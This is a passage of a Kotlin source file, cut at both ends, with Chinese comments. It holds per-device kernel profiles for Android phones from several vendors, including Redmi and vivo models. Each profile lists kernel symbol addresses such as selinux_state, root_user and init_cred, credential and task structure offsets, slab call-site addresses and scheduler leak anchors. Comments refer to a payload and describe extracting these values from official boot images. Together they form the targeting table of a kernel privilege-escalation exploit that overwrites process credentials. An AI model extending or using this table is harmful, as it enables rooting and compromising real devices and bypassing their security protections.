                credSiteLow21 = 0xA6BA4,
                taskAllocLow21 = 0xA2498,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),

        // ==== 额外内核档案（tools/gen_profiles.py 生成） ====

        Profile(
            name = "SER-AN00 / AAK-AN00 / 6.6.118-android15-8",
            prefix = "6.6.118-android15-8-gf17133276a57-abogki518694926-4k",
            release = "6.6.118-android15-8-gf17133276a57-abogki518694926-4k",
            models = listOf("SER-AN00", "AAK-AN00"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803AEBACuL.toLong(),
                "selinux_state" to 0xFFFFFFC0823BA418uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08216AE0CuL.toLong(),
                "root_user" to 0xFFFFFFC08218F228uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08218EF98uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082190CF8uL.toLong(),
                "init_groups" to 0xFFFFFFC082190788uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x536A0,
                taskAllocLow21 = 0x1E0E48,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
        ),


        Profile(
            name = "APH-AN00 / 6.12.58-android16-6",
            prefix = "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
            release = "6.12.58-android16-6-g3a7ac1674240-abogki541502914-4k",
            models = listOf("APH-AN00"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC08051A064uL.toLong(),
                "selinux_state" to 0xFFFFFFC0827E7A60uL.toLong(),
                "root_user" to 0xFFFFFFC0825723B0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082572138uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082573D48uL.toLong(),
                "init_groups" to 0xFFFFFFC082573878uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x19C474,
                taskAllocLow21 = 0x1F0D64,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),


        Profile(
            name = "BVL-AN00 / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-g7d3922fade43",
            release = "6.1.157-android14-11-g7d3922fade43",
            models = listOf("BVL-AN00"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0084AC368uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A84B038uL.toLong(),
                "root_user" to 0xFFFFFFC00A212C60uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A2129D0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A2144F0uL.toLong(),
                "init_groups" to 0xFFFFFFC00A213F80uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x3B74C,
                taskAllocLow21 = 0xFF0D0,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),


        Profile(
            name = "CGL-W60 / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-gaaa383620ebf",
            release = "6.1.157-android14-11-gaaa383620ebf",
            models = listOf("CGL-W60"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0083C096CuL.toLong(),
                "selinux_state" to 0xFFFFFFC00A6FDE40uL.toLong(),
                "root_user" to 0xFFFFFFC00A0D09D8uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A0D0748uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A0D2268uL.toLong(),
                "init_groups" to 0xFFFFFFC00A0D1CF8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x838, taskComm = 0x848,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x8DE68,
                taskAllocLow21 = 0x196CF0,
                taskAllocBytes = 0x12C0,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),


        Profile(
            name = "ELP-AN00 / 6.1.128-android14-11",
            prefix = "6.1.128-android14-11-gec1055c9cbb5",
            release = "6.1.128-android14-11-gec1055c9cbb5",
            models = listOf("ELP-AN00"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008445C00uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A827FA8uL.toLong(),
                "root_user" to 0xFFFFFFC00A1F2C20uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A1F2990uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A1F44B0uL.toLong(),
                "init_groups" to 0xFFFFFFC00A1F3F40uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x3E244,
                taskAllocLow21 = 0xFBB14,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),


        Profile(
            name = "PTP-AN10 / 6.6.118-android15-8",
            prefix = "6.6.118-android15-8-ga812a1946391-abogki576098434-4k",
            release = "6.6.118-android15-8-ga812a1946391-abogki576098434-4k",
            models = listOf("PTP-AN10"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0803B1340uL.toLong(),
                "selinux_state" to 0xFFFFFFC0823CA418uL.toLong(),
                "root_user" to 0xFFFFFFC08219F228uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08219EF98uL.toLong(),
                "init_ucounts" to 0xFFFFFFC0821A0CF8uL.toLong(),
                "init_groups" to 0xFFFFFFC0821A0788uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x3870C,
                taskAllocLow21 = 0x1CAC20,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xB8,
            ),
            bootSha256 = "8e5773bd15e22991b36a5c01336be587ba26ce39934f6eb7fd0e8247aa6a940c",
            provenance = "PTP-AN10 boot.img (96 MiB partition dump, 100663296 B); kernel at file offset 4096, " +
                "kernel_size 37194240, ramdisk_size 0 (ramdisk lives in init_boot.img); " +
                "verified against the raw Image: do_timer_create@0xFFFFFFC0803B1340 is a real function head, " +
                "+0x94 lands on the post-alloc cbz, init_ucounts[0] == init_user_ns, root_user/init_user_ns refcount=1",
        ),


        Profile(
            name = "PTP-AN10 / 6.6.89-android15-8",
            prefix = "6.6.89-android15-8-g9f1d85cc0389-abogki440235034-4k",
            release = "6.6.89-android15-8-g9f1d85cc0389-abogki440235034-4k",
            models = listOf("PTP-AN10"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080397868uL.toLong(),
                "selinux_state" to 0xFFFFFFC082396FD8uL.toLong(),
                "root_user" to 0xFFFFFFC08216F130uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08216EEA0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082170C00uL.toLong(),
                "init_groups" to 0xFFFFFFC082170690uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x94,
                credSiteLow21 = 0x3C010,
                taskAllocLow21 = 0x37904,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xB8,
            ),
        ),


        Profile(
            name = "ROD2-W09 / 6.1.157-android14-11",
            prefix = "6.1.157-android14-11-g8d63307071ad",
            release = "6.1.157-android14-11-g8d63307071ad",
            models = listOf("ROD2-W09"),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC0084A8CD8uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A84B3A8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A1EAE0CuL.toLong(),
                "root_user" to 0xFFFFFFC00A212BA0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A212910uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A214430uL.toLong(),
                "init_groups" to 0xFFFFFFC00A213EC0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x4B790,
                taskAllocLow21 = 0x103D58,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),

        Profile(
            name = "6.1.128-android14-11",
            prefix = "6.1.128-android14-11-g52c266270871",
            release = "6.1.128-android14-11-g52c266270871",
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC008445DD0uL.toLong(),
                "selinux_state" to 0xFFFFFFC00A827FA8uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC00A1CAE08uL.toLong(),
                "root_user" to 0xFFFFFFC00A1F2C20uL.toLong(),
                "init_user_ns" to 0xFFFFFFC00A1F2990uL.toLong(),
                "init_ucounts" to 0xFFFFFFC00A1F44B0uL.toLong(),
                "init_groups" to 0xFFFFFFC00A1F3F40uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x118, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x840, taskComm = 0x850,
                credSize = 0xB0, credUid = 0x4,
                credSecurity = 0x78, credUser = 0x80,
                credUserNs = 0x88, credUcounts = 0x90, credGroups = 0x98,
            ),
            measured = Measured(
                timerSiteOffset = 0xB8,
                credSiteLow21 = 0x3E244,
                taskAllocLow21 = 0xFBB14,
                taskAllocBytes = 0x1300,
                credReq = 0xB0,
                credAlloc = 0xB0,
            ),
        ),


        Profile(
            name = "BSN-AN00 / 6.12.58-android16-6",
            prefix = "6.12.58-android16-6-g42fcf008ff5c-abogki504518581-4k",
            release = "6.12.58-android16-6-g42fcf008ff5c-abogki504518581-4k",
            models = listOf("BSN-AN00"),
            // 由 BSN-AN00 10.0.0.116 的 boot.img（Image sha256 ff135b77ee…）现场解析：
            // kallsyms 128,754 个符号，_text=0xffffffc080000000；call site 用 BL 解码（含 CFI thunk -0x38）。
            symbols = mapOf(
                "do_timer_create" to 0xffffffc08051a13cuL.toLong(),
                "selinux_state" to 0xffffffc0827e6a08uL.toLong(),
                "panic_on_warn" to 0xffffffc08254afe0uL.toLong(),
                "root_user" to 0xffffffc0825723a0uL.toLong(),
                "init_user_ns" to 0xffffffc082572128uL.toLong(),
                "init_ucounts" to 0xffffffc082573d38uL.toLong(),
                "init_groups" to 0xffffffc082573868uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0x74,   // do_timer_create+0x70 bl kmem_cache_alloc_noprof → 返址 +0x74
                credSiteLow21 = 0x18CA44, // prepare_creds+0x168 bl → 返址 0xffffffc08018ca44
                taskAllocLow21 = 0x1BF994,// copy_process+0x158 bl kmem_cache_alloc_node_noprof
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
            // sched 泄漏锚点（同一份 Image 的 kallsyms 解析所得；前三条与 payload 编译期
            // 默认值逐字节一致，可作交叉校验）。
            schedAnchors = listOf(
                0xFFFFFFC0800E84CCuL.toLong(), // pick_next_task_fair
                0xFFFFFFC08126D080uL.toLong(), // __schedule
                0xFFFFFFC0800E513CuL.toLong(), // finish_task_switch
                0xFFFFFFC0800FAE44uL.toLong(), // try_to_wake_up
                0xFFFFFFC08020637CuL.toLong(), // worker_thread
                0xFFFFFFC08017C904uL.toLong(), // rcu_gp_kthread
                0xFFFFFFC0800FC6C4uL.toLong(), // wake_up_new_task
            ),
        ),

        // 离线解析用户提供的官方 boot.img（100,663,296 B，sha256 37484274…c47e，
        // kernel_size 36,801,024，偏移 4096 起未压缩 Image）：kallsyms 全解，_text
        // 0xffffffc080000000；结构偏移用 .BTF 逐字段核对（cred 0xB8 / task_struct 0x12C0 /
        // k_itimer 0x108）；call site 用 26 位 BL 解码取返址：
        //   do_timer_create+0xa4 bl kmem_cache_alloc      → 返址 0xffffffc080195d50（+0xa8）
        //   prepare_creds+0x20    bl kmem_cache_alloc      → 返址 0xffffffc0800e4064（+0x24，全函数唯一一处）
        //   copy_process+0x13c    bl kmem_cache_alloc_node → 返址 0xffffffc0800ab93c（+0x140）
        Profile(
            name = "Redmi 2510DRK44C / 6.6.118-android15-8",
            prefix = "6.6.118-android15-8-g0908354dac1b",
            release = "6.6.118-android15-8-g0908354dac1b-ab16143355-4k",
            models = listOf(),
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080195CA8uL.toLong(),
                "selinux_state" to 0xFFFFFFC08236A2E0uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08211AE0CuL.toLong(),
                "root_user" to 0xFFFFFFC08213F1E0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC08213EF50uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082140CB0uL.toLong(),
                "init_groups" to 0xFFFFFFC082140740uL.toLong(),
                "init_task" to 0xFFFFFFC08212E280uL.toLong(),
                "init_cred" to 0xFFFFFFC082140748uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x108, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x820, taskComm = 0x830,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xA8,
                credSiteLow21 = 0xE4064,
                taskAllocLow21 = 0xAB93C,
                taskAllocBytes = 0x12C0,
                credReq = 0xB8,
                credAlloc = 0xC0,
            ),
            schedAnchors = listOf(
                0xFFFFFFC0800FD0D4uL.toLong(), // pick_next_task_fair
                0xFFFFFFC0810650FCuL.toLong(), // __schedule
                0xFFFFFFC0800F33D8uL.toLong(), // finish_task_switch
                0xFFFFFFC0800F1970uL.toLong(), // try_to_wake_up
                0xFFFFFFC0800D98C0uL.toLong(), // worker_thread
                0xFFFFFFC08016A038uL.toLong(), // rcu_gp_kthread
                0xFFFFFFC0800F2C5CuL.toLong(), // wake_up_new_task
            ),
            bootSha256 = "37484274a4c91b2fec88e1ae4e9483631c6e96207eac6761a17aaeb6cbf1c47e",
            provenance = "offline: Redmi 2510DRK44C official boot.img kallsyms+BTF",
        ),

        Profile(
            name = "vivo V2505A / 6.12.58-android16-6",
            prefix = "6.12.58-android16-6-gdf8d34cadbf7-abogki584560711-4k",
            release = "6.12.58-android16-6-gdf8d34cadbf7-abogki584560711-4k",
            models = listOf(),   // 只按 release/prefix 匹配，不额外锁机型
            // 离线解析 V2505A 官方 boot.img（Image 41,372,160 B，boot.img sha256
            // 1b6e6abd…c8065）：kallsyms 128,946 条全部解出，_text=0xffffffc080000000；
            // 结构偏移用 .BTF 逐字段核对（cred 26 成员 / task_struct 0x1440 / k_itimer 0x100）；
            // call site 用 BL 反汇编取「返址」：
            //   do_timer_create+0xa8 bl kmem_cache_alloc_noprof → 返址 +0xac（主路径）
            //   prepare_creds+0x28    bl kmem_cache_alloc_noprof → 返址 +0x2c（cred_jar，可达路径）
            //   copy_process+0x13c    bl kmem_cache_alloc_node_noprof → 返址 +0x140
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080517B40uL.toLong(),
                "selinux_state" to 0xFFFFFFC0827D6520uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08253AFE0uL.toLong(),
                "root_user" to 0xFFFFFFC082562958uL.toLong(),
                "init_user_ns" to 0xFFFFFFC0825626E0uL.toLong(),
                "init_ucounts" to 0xFFFFFFC0825642F0uL.toLong(),
                "init_groups" to 0xFFFFFFC082563E20uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x19B1FC,
                taskAllocLow21 = 0x1F2938,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
            schedAnchors = listOf(
                0xFFFFFFC0800D8DA8uL.toLong(), // pick_next_task_fair
                0xFFFFFFC081261674uL.toLong(), // __schedule
                0xFFFFFFC08011B5B4uL.toLong(), // finish_task_switch
                0xFFFFFFC080114018uL.toLong(), // try_to_wake_up
                0xFFFFFFC080208248uL.toLong(), // worker_thread
                0xFFFFFFC080171A08uL.toLong(), // rcu_gp_kthread
                0xFFFFFFC0801F2078uL.toLong(), // wake_up_new_task
            ),
            bootSha256 = "1b6e6abdb730f4649d6bbdfcb6c68fb24dd64bd02f8acd68b85bc31e1c2c8065",
            provenance = "offline: V2505A official boot.img kallsyms+BTF",
        ),

        Profile(
            name = "6.12.58-g142ddad31e60 / 6.12.58-android16-6",
            prefix = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
            release = "6.12.58-android16-6-g142ddad31e60-abogki576095858-4k",
            models = listOf(),
            // 从该镜像解出 124,508 条 kallsyms 与自身 .BTF，七条调度锚点取原始符号入口。
            // 静态反汇编取 BL 返址：do_timer_create+0xa8→+0xac；prepare_creds+0x28→+0x2c；
            // copy_process+0x18c→+0x190（task_struct 缓存）。BTF: task_struct 0x1440、cred 0xb8。
            // credAlloc 为 cred 对象按 64B 对齐的 slab 大小 0xc0；本档案仅离线核验，未真机。
            symbols = mapOf(
                "pick_next_task_fair" to 0xFFFFFFC0800D995CuL.toLong(),
                "__schedule" to 0xFFFFFFC08126F1B8uL.toLong(),
                "finish_task_switch" to 0xFFFFFFC08012F470uL.toLong(),
                "try_to_wake_up" to 0xFFFFFFC080117EA8uL.toLong(),
                "worker_thread" to 0xFFFFFFC080207BC8uL.toLong(),
                "rcu_gp_kthread" to 0xFFFFFFC08018D6F4uL.toLong(),
                "wake_up_new_task" to 0xFFFFFFC080191D9CuL.toLong(),
                "do_timer_create" to 0xFFFFFFC08051A86CuL.toLong(),
                "selinux_state" to 0xFFFFFFC0827E7A60uL.toLong(),
                "panic_on_warn" to 0xFFFFFFC08254AFE0uL.toLong(),
                "root_user" to 0xFFFFFFC0825723B0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082572138uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082573D48uL.toLong(),
                "init_groups" to 0xFFFFFFC082573878uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0xAC,
                credSiteLow21 = 0x1935E4,
                taskAllocLow21 = 0x1F06E0,
                taskAllocBytes = 0x1440,
                credReq = 0xB8,
                credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
            schedAnchors = listOf(
                0xFFFFFFC0800D995CuL.toLong(), // pick_next_task_fair
                0xFFFFFFC08126F1B8uL.toLong(), // __schedule
                0xFFFFFFC08012F470uL.toLong(), // finish_task_switch
                0xFFFFFFC080117EA8uL.toLong(), // try_to_wake_up
                0xFFFFFFC080207BC8uL.toLong(), // worker_thread
                0xFFFFFFC08018D6F4uL.toLong(), // rcu_gp_kthread
                0xFFFFFFC080191D9CuL.toLong(), // wake_up_new_task
            ),
            bootSha256 = "b4cd5d423caef2f2ef811c09711be9a0549c36e3d93b815721a62445e78f4746",
            provenance = "offline: g142ddad31e60 boot.img (abogki576095858-4k) kallsyms+BTF+BL callsites; not device-tested",
        ),


        Profile(
            name = "g45ea5e4bce8a (offsets-only)",
            prefix = "6.12.23-android16-5-g45ea5e4bce8a-abogki445100407-4k",
            release = "6.12.23-android16-5-g45ea5e4bce8a-abogki445100407-4k",
            models = listOf("BKQ-AN10", "MLY-AN00", "BKQ-AN90"),
            // offsets-only：只有 4 个 cred 锚点，没有 text 符号；结构偏移取 6.12 家族实测值
            symbols = mapOf(
                "root_user" to 0xffffffc0823f15d8uL.toLong(),  // 9.7xx G3-01：原档 root_user/init_user_ns 与 init_ucounts/init_groups 两对标签互换
                "init_user_ns" to 0xffffffc0823f1360uL.toLong(),
                "init_ucounts" to 0xffffffc0823f2f70uL.toLong(),
                "init_groups" to 0xffffffc0823f2aa0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
                timerSiteOffset = 0, credSiteLow21 = 0, taskAllocLow21 = 0,
                taskAllocBytes = 0x1440, credReq = 0xB8, credAlloc = 0xC0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BSN-AN10 / 6.12.58-android16-6",
            prefix = "6.12.58-android16-6-g459a4285ccf8-abogki532718632-4k",
            release = "6.12.58-android16-6-g459a4285ccf8-abogki532718632-4k",
            models = listOf("BSN-AN10"),
            // 服务器档案（profile.json）落地：7 个 text 符号 + callsites（BL 解码）+ 结构偏移。
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC08051993CuL.toLong(),
                "selinux_state" to 0xFFFFFFC0827E7A20uL.toLong(),
                "panic_on_warn" to 0x0uL.toLong(),
                "root_user" to 0xFFFFFFC0825723A0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082572128uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082573D38uL.toLong(),
                "init_groups" to 0xFFFFFFC082573868uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xa8,
                itimerFiring = 0xb8, itimerHandling = 0xc0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xb8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xa0,
            ),
            measured = Measured(
                timerSiteOffset = 0xac,
                credSiteLow21 = 0x19b950,
                taskAllocLow21 = 0x1d11d0,
                taskAllocBytes = 0x1440,
                credReq = 0xb8,
                credAlloc = 0xc0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "ABR-AN80 / 6.12.38-android16-5",
            prefix = "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k",
            release = "6.12.38-android16-5-gfde7767f6ef6-abogki481467632-4k",
            models = listOf("MLY-AN00", "BKQ-AN90"),
            // 服务器档案（profile.json）落地：7 个 text 符号 + callsites（BL 解码）+ 结构偏移。
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080D99EC4uL.toLong(),
                "selinux_state" to 0xFFFFFFC0826663C8uL.toLong(),
                "panic_on_warn" to 0x0uL.toLong(),
                "root_user" to 0xFFFFFFC0824017E0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082401568uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082403178uL.toLong(),
                "init_groups" to 0xFFFFFFC082402CA8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xa8,
                itimerFiring = 0xb8, itimerHandling = 0xc0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xb8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xa0,
            ),
            measured = Measured(
                timerSiteOffset = 0xac,
                credSiteLow21 = 0x18a248,
                taskAllocLow21 = 0x1a63b4,
                taskAllocBytes = 0x1440,
                credReq = 0xb8,
                credAlloc = 0xc0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "BKQ-AN90 / 6.12.38-android16-5",
            prefix = "6.12.38-android16-5-g7ae8ec909e03-abogki471017112-4k",
            release = "6.12.38-android16-5-g7ae8ec909e03-abogki471017112-4k",
            models = listOf("YLP-W00", "BKQ-AN10", "MLY-AN00", "BKQ-AN90"),
            // 服务器档案（profile.json）落地：7 个 text 符号 + callsites（BL 解码）+ 结构偏移。
            symbols = mapOf(
                "do_timer_create" to 0xFFFFFFC080D99E44uL.toLong(),
                "selinux_state" to 0xFFFFFFC0826663C8uL.toLong(),
                "panic_on_warn" to 0x0uL.toLong(),
                "root_user" to 0xFFFFFFC0824017E0uL.toLong(),
                "init_user_ns" to 0xFFFFFFC082401568uL.toLong(),
                "init_ucounts" to 0xFFFFFFC082403178uL.toLong(),
                "init_groups" to 0xFFFFFFC082402CA8uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xa8,
                itimerFiring = 0xb8, itimerHandling = 0xc0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xb8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xa0,
            ),
            measured = Measured(
                timerSiteOffset = 0xac,
                credSiteLow21 = 0x189dc4,
                taskAllocLow21 = 0x1a6334,
                taskAllocBytes = 0x1440,
                credReq = 0xb8,
                credAlloc = 0xc0,
                tracePageGfpOff = 24,
            ),
        ),

        Profile(
            name = "gcd85666d7884 (offsets-only)",
            prefix = "6.12.23-android16-5-gcd85666d7884-abogki452537391-4k",
            release = "6.12.23-android16-5-gcd85666d7884-abogki452537391-4k",
            models = listOf(),
            // offsets-only：只有 4 个 cred 锚点，没有 text 符号；结构偏移取 6.12 家族实测值
            symbols = mapOf(
                "root_user" to 0xffffffc0823f15d8uL.toLong(),  // 9.7xx G3-01：原档 root_user/init_user_ns 与 init_ucounts/init_groups 两对标签互换
                "init_user_ns" to 0xffffffc0823f1360uL.toLong(),
                "init_ucounts" to 0xffffffc0823f2f70uL.toLong(),
                "init_groups" to 0xffffffc0823f2aa0uL.toLong(),
            ),
            offsets = Offsets(
                itimerSize = 0x100, itimerNode = 0x78, itimerHead = 0x98, itimerElist = 0xA8,
                itimerFiring = 0xB8, itimerHandling = 0xC0,
                taskCred = 0x900, taskComm = 0x910,
                credSize = 0xB8, credUid = 0x8,
                credSecurity = 0x80, credUser = 0x88,
                credUserNs = 0x90, credUcounts = 0x98, credGroups = 0xA0,
            ),
            measured = Measured(
